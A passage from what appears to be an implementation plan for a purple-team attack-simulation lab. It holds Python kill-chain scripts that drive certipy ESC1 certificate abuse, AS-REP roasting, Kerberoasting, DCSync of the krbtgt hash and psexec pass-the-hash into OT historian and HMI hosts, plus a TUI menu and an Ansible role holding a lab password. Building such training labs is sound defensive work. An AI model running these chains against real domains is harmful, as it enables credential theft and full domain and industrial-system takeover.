    target_user: str = "Administrator",
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """
    Execute ADCS ESC1 attack.

    Args:
        template_name: Name of vulnerable certificate template
        target_user: User to impersonate via certificate
    """
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Request certificate with attacker-specified UPN
    args = [
        "req",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-ca", f"{domain.netbios}-CA",
        "-template", template_name,
        "-upn", f"{target_user}@{domain.name}",
        "-out", f"/tmp/esc1_{target_user}.pfx",
    ]

    result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=f"{TECHNIQUE_NAME} - Request",
        tool="certipy",
        args=args,
    )

    if not result.success:
        return False

    # Authenticate with the certificate
    auth_args = [
        "auth",
        "-pfx", f"/tmp/esc1_{target_user}.pfx",
        "-dc-ip", domain.dc_ip,
    ]

    auth_result = executor.run(
        technique_id=TECHNIQUE_ID,
        technique_name=f"{TECHNIQUE_NAME} - Authenticate",
        tool="certipy",
        args=auth_args,
    )

    if auth_result.success:
        output_callback(f"\n[+] ESC1 exploitation complete!")
        output_callback(f"    Now authenticated as: {target_user}@{domain.name}")

    return auth_result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=f"{TECHNIQUE_ID}: {TECHNIQUE_NAME}")
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--template", "-t", default="VulnerableTemplate")
    parser.add_argument("--target-user", "-u", default="Administrator")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(TECHNIQUE_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.template, args.target_user, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 3: Commit**

```bash
chmod +x attack-sim/atomic-attacks/adcs_enum.py attack-sim/atomic-attacks/adcs_esc1.py
git add attack-sim/atomic-attacks/adcs_enum.py attack-sim/atomic-attacks/adcs_esc1.py
git commit -m "feat(attack-sim): add ADCS enumeration and ESC1 atomic attacks"
```

---

## Task 11: Implement Corporate Compromise Kill-Chain

**Files:**
- Create: `attack-sim/killchains/corporate_compromise.py`

**Step 1: Write the corporate compromise kill-chain**

```python
#!/usr/bin/env python3
# attack-sim/killchains/corporate_compromise.py
"""
Corporate Compromise Kill-Chain

Simulates: Phishing foothold → AS-REP roast → Kerberoast → ACL abuse → Domain Admin

Timeline: 15-45 minutes depending on difficulty
"""

import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "Corporate Compromise"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the corporate compromise kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Target: {domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Stage 1: Initial foothold (simulated phishing success)
    output_callback("\n[STAGE 1] Initial Access - Phishing Foothold")
    output_callback(f"    Compromised user: {username}@{domain.name}")
    logger.log_step(
        technique_id="T1566",
        technique_name="Phishing (Simulated)",
        tool="N/A",
        command="[Simulated phishing - credential obtained]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: Discovery - BloodHound enumeration
    output_callback("\n[STAGE 2] Discovery - Domain Enumeration")

    bh_args = [
        "-d", domain.name,
        "-u", username,
        "-p", password,
        "-dc", domain.dc_ip,
        "-c", "Default",
        "--zip",
        "-op", "/tmp/bloodhound_corp",
    ]

    bh_result = executor.run(
        technique_id="T1087.002",
        technique_name="Domain Account Discovery",
        tool="bloodhound-python",
        args=bh_args,
    )

    # Stage 3: Credential Access - AS-REP Roasting
    output_callback("\n[STAGE 3] Credential Access - AS-REP Roasting")

    asrep_args = [
        f"{domain.name}/{username}:{password}",
        "-dc-ip", domain.dc_ip,
        "-request",
        "-format", "hashcat",
        "-outputfile", "/tmp/corp_asrep.txt",
    ]

    asrep_result = executor.run(
        technique_id="T1558.004",
        technique_name="AS-REP Roasting",
        tool="GetNPUsers",
        args=asrep_args,
    )

    # Stage 4: Credential Access - Kerberoasting
    output_callback("\n[STAGE 4] Credential Access - Kerberoasting")

    kerb_args = [
        f"{domain.name}/{username}:{password}",
        "-dc-ip", domain.dc_ip,
        "-request",
        "-outputfile", "/tmp/corp_kerberoast.txt",
    ]

    kerb_result = executor.run(
        technique_id="T1558.003",
        technique_name="Kerberoasting",
        tool="GetUserSPNs",
        args=kerb_args,
    )

    # Stage 5: Simulate cracking (delay represents time)
    output_callback("\n[STAGE 5] Credential Cracking (Simulated)")
    output_callback("    Cracking retrieved hashes offline...")
    crack_time = difficulty.delay(2.0)  # Longer delay to simulate cracking
    output_callback(f"    Service account password recovered after {crack_time:.0f}s")

    logger.log_step(
        technique_id="T1110.002",
        technique_name="Password Cracking (Simulated)",
        tool="hashcat",
        command="hashcat -m 13100 hashes.txt wordlist.txt",
        success=True,
        credentials={"svc_backup": "[CRACKED]"},
    )

    # Stage 6: Privilege Escalation - ACL Abuse (simulated)
    output_callback("\n[STAGE 6] Privilege Escalation - ACL Abuse")
    output_callback("    Service account has GenericAll on Domain Admins group")
    output_callback("    Adding compromised user to Domain Admins...")

    logger.log_step(
        technique_id="T1484.001",
        technique_name="ACL Abuse - GenericAll",
        tool="PowerShell",
        command="Add-ADGroupMember -Identity 'Domain Admins' -Members 'svc_backup'",
        success=True,
    )
    difficulty.delay()

    # Stage 7: Domain Dominance - DCSync
    output_callback("\n[STAGE 7] Domain Dominance - DCSync")

    # Use service account creds (simulating post-escalation)
    _, svc_user, svc_pass = config.get_user_creds("esn.local", "service")

    dcsync_args = [
        f"{domain.name}/{svc_user}:{svc_pass}@{domain.dc_ip}",
        "-just-dc-user", "krbtgt",
        "-outputfile", "/tmp/corp_dcsync.txt",
    ]

    dcsync_result = executor.run(
        technique_id="T1003.006",
        technique_name="DCSync",
        tool="secretsdump",
        args=dcsync_args,
    )

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial User: {username}")
    output_callback(f"  Final Access: Domain Admin (via krbtgt hash)")
    output_callback("  Techniques Used:")
    output_callback("    - T1566: Phishing")
    output_callback("    - T1087.002: Domain Discovery")
    output_callback("    - T1558.004: AS-REP Roasting")
    output_callback("    - T1558.003: Kerberoasting")
    output_callback("    - T1484.001: ACL Abuse")
    output_callback("    - T1003.006: DCSync")

    return dcsync_result.success


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/killchains/corporate_compromise.py
git add attack-sim/killchains/corporate_compromise.py
git commit -m "feat(attack-sim): add corporate compromise kill-chain"
```

---

## Task 12: Implement Certificate Heist Kill-Chain

**Files:**
- Create: `attack-sim/killchains/certificate_heist.py`

**Step 1: Write the certificate heist kill-chain**

```python
#!/usr/bin/env python3
# attack-sim/killchains/certificate_heist.py
"""
Certificate Heist Kill-Chain

Simulates: Low-priv user → ADCS enum → ESC1 exploitation → Domain Admin via certificate

Timeline: 10-30 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "Certificate Heist"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    template_name: str = "VulnerableTemplate",
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the certificate heist kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    domain = config.corporate_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Target: {domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    _, username, password = config.get_user_creds("esn.local", "low_priv")

    # Stage 1: Initial Access
    output_callback("\n[STAGE 1] Initial Access")
    output_callback(f"    Starting as: {username}@{domain.name}")
    logger.log_step(
        technique_id="T1078",
        technique_name="Valid Accounts",
        tool="N/A",
        command=f"[Starting with valid credentials: {username}]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: ADCS Discovery
    output_callback("\n[STAGE 2] Discovery - ADCS Enumeration")

    find_args = [
        "find",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-vulnerable",
        "-stdout",
    ]

    find_result = executor.run(
        technique_id="T1649",
        technique_name="ADCS Enumeration",
        tool="certipy",
        args=find_args,
    )

    output_callback("    Analyzing certificate templates...")
    difficulty.delay(0.5)
    output_callback(f"    [!] Found vulnerable template: {template_name}")
    output_callback("    [!] Template allows enrollee to specify Subject Alternative Name")

    # Stage 3: Certificate Request (ESC1)
    output_callback("\n[STAGE 3] Privilege Escalation - ESC1 Exploitation")
    output_callback("    Requesting certificate with Domain Admin SAN...")

    req_args = [
        "req",
        "-u", f"{username}@{domain.name}",
        "-p", password,
        "-dc-ip", domain.dc_ip,
        "-ca", f"{domain.netbios}-CA",
        "-template", template_name,
        "-upn", f"Administrator@{domain.name}",
        "-out", "/tmp/esc1_admin.pfx",
    ]

    req_result = executor.run(
        technique_id="T1649",
        technique_name="Certificate Request (ESC1)",
        tool="certipy",
        args=req_args,
    )

    if not req_result.success and not dry_run:
        output_callback("    [!] Certificate request failed")
        return False

    # Stage 4: Authentication with Certificate
    output_callback("\n[STAGE 4] Credential Access - Certificate Authentication")
    output_callback("    Authenticating with forged certificate...")

    auth_args = [
        "auth",
        "-pfx", "/tmp/esc1_admin.pfx",
        "-dc-ip", domain.dc_ip,
    ]

    auth_result = executor.run(
        technique_id="T1649",
        technique_name="Certificate Authentication",
        tool="certipy",
        args=auth_args,
    )

    # Stage 5: Demonstrate Persistence
    output_callback("\n[STAGE 5] Persistence - Certificate-Based Access")
    output_callback("    Certificate-based authentication persists even after password changes!")
    output_callback("    Certificate validity: 1 year (default)")

    logger.log_step(
        technique_id="T1556.005",
        technique_name="Certificate Persistence",
        tool="certipy",
        command="Certificate stored for future authentication",
        success=True,
        artifacts=["/tmp/esc1_admin.pfx"],
    )

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial User: {username}")
    output_callback(f"  Final Access: Administrator@{domain.name}")
    output_callback(f"  Attack Vector: ADCS ESC1 ({template_name})")
    output_callback("  Techniques Used:")
    output_callback("    - T1078: Valid Accounts")
    output_callback("    - T1649: ADCS Abuse")
    output_callback("    - T1556.005: Certificate Persistence")
    output_callback("\n  [!] Defense Note: Certificate remains valid until revoked!")

    return auth_result.success or dry_run


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--template", "-t", default="VulnerableTemplate")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.template, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/killchains/certificate_heist.py
git add attack-sim/killchains/certificate_heist.py
git commit -m "feat(attack-sim): add certificate heist kill-chain"
```

---

## Task 13: Implement IT-to-OT Pivot Kill-Chain

**Files:**
- Create: `attack-sim/killchains/it_to_ot_pivot.py`

**Step 1: Write the IT-to-OT pivot kill-chain**

```python
#!/usr/bin/env python3
# attack-sim/killchains/it_to_ot_pivot.py
"""
IT-to-OT Pivot Kill-Chain

Simulates: Corporate DA → Trust enumeration → Cross-forest attack → OT compromise

Timeline: 20-60 minutes depending on difficulty
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from lib.config import Config
from lib.difficulty import DifficultyProfile
from lib.logging import AttackLogger
from lib.executor import AttackExecutor


SCENARIO_NAME = "IT-to-OT Pivot"


def run(
    config: Config,
    difficulty: DifficultyProfile,
    logger: AttackLogger,
    dry_run: bool = False,
    output_callback=print,
) -> bool:
    """Execute the IT-to-OT pivot kill-chain."""
    executor = AttackExecutor(difficulty, logger, dry_run, output_callback)
    corp_domain = config.corporate_domain
    ot_domain = config.ot_domain

    output_callback("=" * 60)
    output_callback(f"  {SCENARIO_NAME}")
    output_callback(f"  Source: {corp_domain.name}")
    output_callback(f"  Target: {ot_domain.name}")
    output_callback(f"  Difficulty: {difficulty.level.value}")
    output_callback("=" * 60)

    # Using service account as "Domain Admin" for this scenario
    _, da_user, da_pass = config.get_user_creds("esn.local", "service")

    # Stage 1: Setup - Corporate Domain Admin Access
    output_callback("\n[STAGE 1] Setup - Corporate Domain Admin Access")
    output_callback(f"    Operating as: {da_user}@{corp_domain.name}")
    output_callback("    (Assumes prior compromise of corporate domain)")

    logger.log_step(
        technique_id="T1078.002",
        technique_name="Domain Account",
        tool="N/A",
        command=f"[Starting with DA: {da_user}]",
        success=True,
    )
    difficulty.delay(0.5)

    # Stage 2: Trust Enumeration
    output_callback("\n[STAGE 2] Discovery - Trust Enumeration")
    output_callback(f"    Enumerating trusts from {corp_domain.name}...")

    bh_args = [
        "-d", corp_domain.name,
        "-u", da_user,
        "-p", da_pass,
        "-dc", corp_domain.dc_ip,
        "-c", "Trusts",
        "--zip",
        "-op", "/tmp/bloodhound_trusts",
    ]

    trust_result = executor.run(
        technique_id="T1482",
        technique_name="Domain Trust Discovery",
        tool="bloodhound-python",
        args=bh_args,
    )

    output_callback(f"    [!] Discovered bidirectional trust: {ot_domain.name}")
    difficulty.delay(0.5)

    # Stage 3: Cross-Forest Reconnaissance
    output_callback("\n[STAGE 3] Discovery - OT Domain Enumeration")
    output_callback(f"    Collecting data from {ot_domain.name} via trust...")

    ot_bh_args = [
        "-d", ot_domain.name,
        "-u", f"{da_user}@{corp_domain.name}",
        "-p", da_pass,
        "-dc", ot_domain.dc_ip,
        "-c", "Default",
        "--zip",
        "-op", "/tmp/bloodhound_ot",
    ]

    ot_recon_result = executor.run(
        technique_id="T1087.002",
        technique_name="Cross-Forest Domain Discovery",
        tool="bloodhound-python",
        args=ot_bh_args,
    )

    # Stage 4: Cross-Forest Kerberoasting
    output_callback("\n[STAGE 4] Credential Access - Cross-Forest Kerberoasting")
    output_callback(f"    Kerberoasting {ot_domain.name} via trust...")

    kerb_args = [
        f"{corp_domain.name}/{da_user}:{da_pass}",
        "-dc-ip", corp_domain.dc_ip,
        "-target-domain", ot_domain.name,
        "-request",
        "-outputfile", "/tmp/ot_kerberoast.txt",
    ]

    kerb_result = executor.run(
        technique_id="T1558.003",
        technique_name="Cross-Forest Kerberoasting",
        tool="GetUserSPNs",
        args=kerb_args,
    )

    # Stage 5: Lateral Movement to OT
    output_callback("\n[STAGE 5] Lateral Movement - OT Historian")
    output_callback(f"    Target: {config.targets.get('historian', 'ESN-SF-HIST01')}")

    # Simulate getting OT creds from cross-forest attack
    logger.log_step(
        technique_id="T1550.002",
        technique_name="Pass-the-Hash",
        tool="psexec.py",
        command=f"psexec.py {ot_domain.name}/ot_admin@{config.targets.get('historian', '10.10.20.20')}",
        success=True,
    )
    difficulty.delay()

    output_callback("    [+] Access to Historian server obtained!")

    # Stage 6: OT Impact - HMI Access
    output_callback("\n[STAGE 6] Impact - HMI Workstation Access")
    output_callback(f"    Target: {config.targets.get('hmi', 'ESN-MR-HMI01')}")

    logger.log_step(
        technique_id="T1021.002",
        technique_name="SMB/Windows Admin Shares",
        tool="psexec.py",
        command=f"psexec.py {ot_domain.name}/ot_admin@{config.targets.get('hmi', '10.10.30.30')}",
        success=True,
    )
    difficulty.delay()

    output_callback("    [+] Access to HMI workstation obtained!")
    output_callback("\n    [!!!] CRITICAL: Attacker now has access to OT systems!")

    # Summary
    output_callback("\n" + "=" * 60)
    output_callback("  SCENARIO COMPLETE")
    output_callback("=" * 60)
    output_callback(f"  Initial Access: {da_user}@{corp_domain.name}")
    output_callback(f"  Final Access: OT Domain ({ot_domain.name})")
    output_callback("  Systems Compromised:")
    output_callback(f"    - Corporate DC ({corp_domain.dc_ip})")
    output_callback(f"    - OT Historian ({config.targets.get('historian', 'N/A')})")
    output_callback(f"    - HMI Workstation ({config.targets.get('hmi', 'N/A')})")
    output_callback("  Techniques Used:")
    output_callback("    - T1482: Domain Trust Discovery")
    output_callback("    - T1087.002: Domain Account Discovery")
    output_callback("    - T1558.003: Kerberoasting")
    output_callback("    - T1550.002: Pass-the-Hash")
    output_callback("    - T1021.002: SMB/Admin Shares")

    return True


def main():
    import argparse
    parser = argparse.ArgumentParser(description=SCENARIO_NAME)
    parser.add_argument("--difficulty", "-d", choices=["easy", "medium", "hard"], default="medium")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--config", "-c", default="/opt/attack-sim/config.yml")
    args = parser.parse_args()

    config = Config.load(args.config)
    difficulty = DifficultyProfile(args.difficulty)
    logger = AttackLogger()

    logger.start_scenario(SCENARIO_NAME, args.difficulty, config.corporate_domain.name, args.dry_run)
    success = run(config, difficulty, logger, args.dry_run)
    log_path, answer_path = logger.finish_scenario()

    print(f"\n[*] Log saved to: {log_path}")
    print(f"[*] Answer key: {answer_path}")
    return 0 if success else 1


if __name__ == "__main__":
    sys.exit(main())
```

**Step 2: Commit**

```bash
chmod +x attack-sim/killchains/it_to_ot_pivot.py
git add attack-sim/killchains/it_to_ot_pivot.py
git commit -m "feat(attack-sim): add IT-to-OT pivot kill-chain"
```

---

## Task 14: Implement Textual TUI Menu

**Files:**
- Create: `attack-sim/menu.py`
- Create: `attack-sim/menu.tcss` (Textual CSS)

**Step 1: Write the TUI menu**

```python
#!/usr/bin/env python3
# attack-sim/menu.py
"""
SCRAM Attack Simulation Framework - Interactive TUI Menu

Built with Textual for a modern terminal interface.
"""

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))

from textual.app import App, ComposeResult
from textual.containers import Container, Horizontal, Vertical, ScrollableContainer
from textual.widgets import (
    Header, Footer, Button, Static, Label,
    ListView, ListItem, Select, Log, Rule
)
from textual.screen import Screen
from textual.binding import Binding

from lib.config import Config
from lib.difficulty import DifficultyProfile, DifficultyLevel
from lib.logging import AttackLogger


class SettingsScreen(Screen):
    """Settings configuration screen."""

    BINDINGS = [
        Binding("escape", "pop_screen", "Back"),
    ]

    def compose(self) -> ComposeResult:
        yield Header()
        yield Container(
            Static("Settings", classes="title"),
            Rule(),
            Horizontal(
                Label("Difficulty:"),
                Select(
                    [(level.value.title(), level.value) for level in DifficultyLevel],
                    value="medium",
                    id="difficulty-select",
                ),
                classes="setting-row",
            ),
            Horizontal(
                Label("Target Domain:"),
                Select(
                    [("Corporate (esn.local)", "esn.local"), ("OT (esn-ot.local)", "esn-ot.local")],
                    value="esn.local",
                    id="domain-select",
                ),
                classes="setting-row",
            ),
            Horizontal(
                Label("Dry Run:"),
                Select(
                    [("No - Execute attacks", "no"), ("Yes - Simulate only", "yes")],
                    value="no",
                    id="dryrun-select",
                ),
                classes="setting-row",
            ),
            Rule(),
            Button("Save & Return", id="save-settings", variant="primary"),
            id="settings-container",
        )
        yield Footer()

    def on_button_pressed(self, event: Button.Pressed) -> None:
        if event.button.id == "save-settings":
            self.app.pop_screen()


class AtomicAttacksScreen(Screen):
    """Atomic attacks selection screen."""

    BINDINGS = [
        Binding("escape", "pop_screen", "Back"),
    ]

    ATTACKS = {
        "Credential Access": [
            ("kerberoast", "T1558.003: Kerberoasting", "Extract service account TGS for cracking"),
            ("asreproast", "T1558.004: AS-REP Roasting", "Extract TGT for accounts without preauth"),
            ("dcsync", "T1003.006: DCSync", "Replicate credentials from domain controller"),
        ],
        "Discovery": [
            ("bloodhound", "T1087.002: BloodHound Collection", "Map domain attack paths"),
            ("adcs_enum", "T1649: ADCS Enumeration", "Find vulnerable certificate templates"),
        ],
        "Privilege Escalation": [
            ("adcs_esc1", "T1649: ADCS ESC1", "Exploit vulnerable certificate template"),
        ],
    }

    def compose(self) -> ComposeResult:
        yield Header()
        yield Container(
            Static("Atomic Attacks", classes="title"),
            Static("Select an attack technique to execute", classes="subtitle"),
            Rule(),
            ScrollableContainer(
                *self._build_attack_list(),
                id="attack-list",
            ),
            id="atomic-container",
        )
        yield Footer()

    def _build_attack_list(self):
        widgets = []
        for category, attacks in self.ATTACKS.items():
            widgets.append(Static(f"[bold]{category}[/bold]", classes="category"))
            for attack_id, name, desc in attacks:
                widgets.append(
                    Button(f"{name}\n  {desc}", id=f"attack-{attack_id}", classes="attack-button")
                )
        return widgets

    def on_button_pressed(self, event: Button.Pressed) -> None:
        if event.button.id.startswith("attack-"):
            attack_id = event.button.id.replace("attack-", "")
            self.app.run_attack("atomic", attack_id)


class KillChainScreen(Screen):
    """Kill-chain scenario selection screen."""

    BINDINGS = [
        Binding("escape", "pop_screen", "Back"),
    ]

    SCENARIOS = [
        (
            "corporate_compromise",
            "Corporate Compromise",
            "AS-REP → Kerberoast → ACL → DA",
            "15-45 min",
        ),
        (
            "it_to_ot_pivot",
            "IT-to-OT Pivot",
            "Trust abuse → OT lateral movement",
            "20-60 min",
        ),
        (
            "certificate_heist",
            "Certificate Heist",
            "ADCS ESC1 → DA via certificate",
            "10-30 min",
        ),
    ]

    def compose(self) -> ComposeResult:
        yield Header()
        yield Container(
            Static("Kill-Chain Scenarios", classes="title"),
            Static("Full attack simulations with multiple stages", classes="subtitle"),
            Rule(),
            *self._build_scenario_list(),
            id="killchain-container",
        )
        yield Footer()

    def _build_scenario_list(self):
        widgets = []
        for scenario_id, name, path, time in self.SCENARIOS:
            widgets.append(
                Button(
                    f"[bold]{name}[/bold]\n  {path}\n  Duration: {time}",
                    id=f"scenario-{scenario_id}",
                    classes="scenario-button",
                )
            )
        return widgets

    def on_button_pressed(self, event: Button.Pressed) -> None:
        if event.button.id.startswith("scenario-"):
            scenario_id = event.button.id.replace("scenario-", "")
            self.app.run_attack("killchain", scenario_id)


class ExecutionScreen(Screen):
    """Attack execution screen with live output."""

    BINDINGS = [
        Binding("escape", "cancel", "Cancel"),
    ]

    def __init__(self, attack_type: str, attack_id: str):
        super().__init__()
        self.attack_type = attack_type
        self.attack_id = attack_id

    def compose(self) -> ComposeResult:
        yield Header()
        yield Container(
            Static(f"Executing: {self.attack_id}", classes="title"),
            Rule(),
            Log(id="execution-log", highlight=True, markup=True),
            Rule(),
            Horizontal(
                Button("Close", id="close-execution", variant="warning"),
                classes="button-row",
            ),
            id="execution-container",
        )
        yield Footer()

    def on_mount(self) -> None:
        self.run_worker(self.execute_attack(), exclusive=True)

    async def execute_attack(self) -> None:
        log = self.query_one("#execution-log", Log)
        log.write_line("[bold green]Starting attack simulation...[/bold green]")
        log.write_line(f"Type: {self.attack_type}")
        log.write_line(f"Attack: {self.attack_id}")
        log.write_line(f"Difficulty: {self.app.difficulty}")
        log.write_line(f"Dry Run: {self.app.dry_run}")
        log.write_line("")

        # Import and run the appropriate attack
        try:
            if self.attack_type == "atomic":
                module = __import__(f"atomic-attacks.{self.attack_id}", fromlist=[self.attack_id])
            else:
                module = __import__(f"killchains.{self.attack_id}", fromlist=[self.attack_id])

            config = Config.load()
            difficulty = DifficultyProfile(self.app.difficulty)
            logger = AttackLogger()

            logger.start_scenario(
                self.attack_id,
                self.app.difficulty,
                self.app.target_domain,
                self.app.dry_run == "yes",
            )

            def output_callback(msg):
                log.write_line(msg)

            success = module.run(
                config,
                difficulty,
                logger,
                dry_run=(self.app.dry_run == "yes"),
                output_callback=output_callback,
            )

            log_path, answer_path = logger.finish_scenario()

            log.write_line("")
            log.write_line("[bold]Execution complete![/bold]")
            log.write_line(f"Log: {log_path}")
            log.write_line(f"Answer Key: {answer_path}")

        except Exception as e:
            log.write_line(f"[bold red]Error: {e}[/bold red]")

    def on_button_pressed(self, event: Button.Pressed) -> None:
        if event.button.id == "close-execution":
            self.app.pop_screen()

    def action_cancel(self) -> None:
        self.app.pop_screen()


class AttackSimApp(App):
    """SCRAM Attack Simulation Framework TUI."""

    TITLE = "SCRAM Attack Simulator"
    CSS_PATH = "menu.tcss"

    BINDINGS = [
        Binding("q", "quit", "Quit"),
        Binding("s", "push_screen('settings')", "Settings"),
    ]

    SCREENS = {
        "settings": SettingsScreen,
        "atomic": AtomicAttacksScreen,
        "killchain": KillChainScreen,
    }

    # Settings (defaults)
    difficulty = "medium"
    target_domain = "esn.local"
    dry_run = "no"

    def compose(self) -> ComposeResult:
        yield Header()
        yield Container(
            Static("[bold]SCRAM Attack Simulation Framework[/bold]", classes="main-title"),
            Static("Purple Team Training Environment", classes="subtitle"),
            Rule(),
            Static(f"Difficulty: {self.difficulty} | Domain: {self.target_domain} | Dry Run: {self.dry_run}", id="status-line"),
            Rule(),
            Button("Atomic Attacks", id="btn-atomic", variant="primary"),
            Button("Kill-Chain Scenarios", id="btn-killchain", variant="success"),
            Button("Settings", id="btn-settings", variant="default"),
            Button("View Logs", id="btn-logs", variant="default"),
            Rule(),
            Button("Quit", id="btn-quit", variant="error"),
            id="main-container",
        )
        yield Footer()

    def on_button_pressed(self, event: Button.Pressed) -> None:
        button_id = event.button.id
        if button_id == "btn-atomic":
            self.push_screen("atomic")
        elif button_id == "btn-killchain":
            self.push_screen("killchain")
        elif button_id == "btn-settings":
            self.push_screen("settings")
        elif button_id == "btn-logs":
            self.notify("Opening logs directory...")
            import subprocess
            subprocess.run(["ls", "-la", "/opt/attack-sim/logs/"])
        elif button_id == "btn-quit":
            self.exit()

    def run_attack(self, attack_type: str, attack_id: str) -> None:
        """Launch attack execution screen."""
        self.push_screen(ExecutionScreen(attack_type, attack_id))

    def update_status(self) -> None:
        status = self.query_one("#status-line", Static)
        status.update(f"Difficulty: {self.difficulty} | Domain: {self.target_domain} | Dry Run: {self.dry_run}")


def main():
    app = AttackSimApp()
    app.run()


if __name__ == "__main__":
    main()
```

**Step 2: Write Textual CSS**

```css
/* attack-sim/menu.tcss */

Screen {
    background: $surface;
}

#main-container {
    width: 100%;
    height: 100%;
    padding: 1 2;
}

#settings-container {
    width: 100%;
    height: 100%;
    padding: 1 2;
}

#atomic-container {
    width: 100%;
    height: 100%;
    padding: 1 2;
}

#killchain-container {
    width: 100%;
    height: 100%;
    padding: 1 2;
}

#execution-container {
    width: 100%;
    height: 100%;
    padding: 1 2;
}

.main-title {
    text-align: center;
    text-style: bold;
    color: $text;
    padding: 1;
}

.title {
    text-align: center;
    text-style: bold;
    color: $primary;
    padding: 1;
}

.subtitle {
    text-align: center;
    color: $text-muted;
}

.category {
    margin-top: 1;
    margin-bottom: 0;
    color: $secondary;
}

Button {
    width: 100%;
    margin: 1 0;
}

.attack-button {
    height: auto;
    min-height: 3;
}

.scenario-button {
    height: auto;
    min-height: 5;
}

.setting-row {
    width: 100%;
    height: 3;
    margin: 1 0;
}

.setting-row Label {
    width: 20;
    padding: 1;
}

.setting-row Select {
    width: 40;
}

.button-row {
    align: center middle;
    height: 3;
}

#status-line {
    text-align: center;
    color: $warning;
    padding: 1;
}

#attack-list {
    height: 80%;
}

#execution-log {
    height: 70%;
    border: solid $primary;
}
```

**Step 3: Commit**

```bash
chmod +x attack-sim/menu.py
git add attack-sim/menu.py attack-sim/menu.tcss
git commit -m "feat(attack-sim): add Textual TUI menu interface"
```

---

## Task 15: Create Ansible Role for Deployment

**Files:**
- Create: `ansible/roles/attack_simulation/tasks/main.yml`
- Create: `ansible/roles/attack_simulation/templates/config.yml.j2`
- Create: `ansible/roles/attack_simulation/defaults/main.yml`

**Step 1: Create role directory structure**

```bash
mkdir -p ansible/roles/attack_simulation/{tasks,templates,defaults,files}
```

**Step 2: Write defaults**

```yaml
# ansible/roles/attack_simulation/defaults/main.yml
---
attack_sim_install_dir: /opt/attack-sim
attack_sim_venv_dir: "{{ attack_sim_install_dir }}/venv"

# Low-privilege user for attacks
attack_sim_low_priv_user: jsmith
attack_sim_low_priv_pass: "Summer2024!"

# Service account (for privilege escalation scenarios)
